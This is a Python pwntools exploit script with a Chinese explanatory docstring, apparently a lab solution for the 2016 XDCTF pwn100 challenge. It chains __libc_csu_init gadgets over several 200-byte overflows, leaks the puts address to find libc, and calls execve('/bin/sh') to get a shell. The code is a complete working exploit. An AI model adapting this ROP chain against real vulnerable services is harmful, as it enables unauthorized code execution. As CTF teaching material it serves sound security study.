#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-7 选做题 ret2csu（2016 XDCTF pwn100，x86-64）—— CTF-wiki 中级 ROP
思路：64 位、开 NX、无 PIE/Canary，PLT 只有 puts/setbuf/read，无 write/system。
     漏洞函数 0x40068e 用 read 包装器恰好读入 200 字节到 [rbp-0x40]，
     覆盖返回地址偏移 = 0x40 + 8 = 72。
     借助 __libc_csu_init 的两段 gadget 控制 rdi/rsi/rdx 并间接 call：
       csu_pop  (0x40075a): pop rbx;rbp;r12;r13;r14;r15; ret
       csu_call (0x400740): mov rdx,r13; mov rsi,r14; mov edi,r15d;
                            call [r12+rbx*8]; ... ; ret
     因单条链超过 200 字节，拆成多次溢出：
       ① csu 调 read(0, 0x601100, 0x200)，把 puts@plt 与 "/bin/sh" 暂存到
          .bss 页内空闲区（避开 0x601050 处的 stdout/stdin 指针）；
       ② csu 以 [0x601100]=puts@plt 间接调用 puts(puts@got)，泄露 puts 地址；
          本机 libc 已知 -> libc_base -> execve；
       ③ csu 调 read 把 execve 地址写入 bss，再 csu 间接调用
          execve("/bin/sh", 0, 0) 直接替换进程拿 shell。
     每次溢出 payload 必须恰好 200 字节（read 包装器逐字节读满 200）。
为何用 execve 而非 system：csu 间接 call 时栈相对 16 字节失配 8 字节，
     read/puts/execve 等不使用对齐 SSE 指令的函数可容忍；而 system 内部
     do_system 用了 movaps，失配即 SIGSEGV。又因单链被限制在 200 字节，
     无法再插入对齐用的 ret gadget，故选用 execve 系统调用包装直接拿 shell。
"""
from pwn import *

context(arch='amd64', os='linux', log_level='info')

BIN  = './pwn100'
elf  = ELF(BIN)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
io   = process(BIN)

offset   = 72
csu_pop  = 0x40075a
csu_call = 0x400740
vuln     = 0x40068e
read_got = elf.got['read']        # 0x601028
puts_got = elf.got['puts']        # 0x601018
puts_plt = elf.plt['puts']        # 0x400500
bss_buf  = 0x601100               # 暂存 puts@plt 函数指针
binsh    = 0x601200               # 暂存 "/bin/sh"
fn_ptr   = 0x601300               # 暂存 execve 地址

def csu_chain(rbx, rbp, r12, r13, r14, r15, ret_to):
    """csu_pop + 6 寄存器 + csu_call + 收尾(add rsp,8 + 6 pop) + ret_to，共 128 字节"""
    return flat([csu_pop, rbx, rbp, r12, r13, r14, r15, csu_call,
                 0, 0, 0, 0, 0, 0, 0, ret_to])

# ---- ① read(0, bss_buf, 0x200) 暂存，返回漏洞函数 ----
p1 = b'A' * offset + csu_chain(0, 1, read_got, 0x200, bss_buf, 0, vuln)
assert len(p1) == 200, len(p1)
io.send(p1)
io.recvuntil(b'bye~\n')
staging = flat([puts_plt]).ljust(0x100, b'\x00') + b'/bin/sh\x00'.ljust(0x100, b'\x00')
io.send(staging)                  # 由 csu read 读入 bss

# ---- ② puts(puts@got) 泄露，返回漏洞函数 ----
p2 = b'A' * offset + csu_chain(0, 1, bss_buf, 0, 0, puts_got, vuln)
assert len(p2) == 200, len(p2)
io.send(p2)
io.recvuntil(b'bye~\n')
leak = io.recvuntil(b'\n', drop=True)
puts_addr = u64(leak.ljust(8, b'\x00'))
libc_base = puts_addr - libc.symbols['puts']
execve    = libc_base + libc.symbols['execve']
log.info(f'puts @ {hex(puts_addr)}')
log.success(f'libc base = {hex(libc_base)}, execve = {hex(execve)}')

# ---- ③ 把 execve 地址 read 进 bss，再 csu 间接调用 execve("/bin/sh",0,0) ----
p3 = b'A' * offset + csu_chain(0, 1, read_got, 0x100, fn_ptr, 0, vuln)
assert len(p3) == 200, len(p3)
io.send(p3)
io.recvuntil(b'bye~\n')
io.send(flat([execve]).ljust(0x100, b'\x00'))   # 写入 execve 地址

# r15->edi=binsh(rdi), r14->rsi=0, r13->rdx=0
p4 = b'A' * offset + csu_chain(0, 1, fn_ptr, 0, 0, binsh, vuln)
assert len(p4) == 200, len(p4)
io.send(p4)
io.recvuntil(b'bye~\n')

io.sendline(b'echo RET2CSU_PWNED; id')
_out = io.recvuntil(b'groups', timeout=5)
try:
    _out += io.recv(timeout=0.5)
except Exception:
    pass
import sys as _s; _s.stdout.write(_out.decode('utf-8','replace')); _s.stdout.flush()
log.success('ret2csu (pwn100): shell obtained!')
io.sendline(b'exit')
io.close()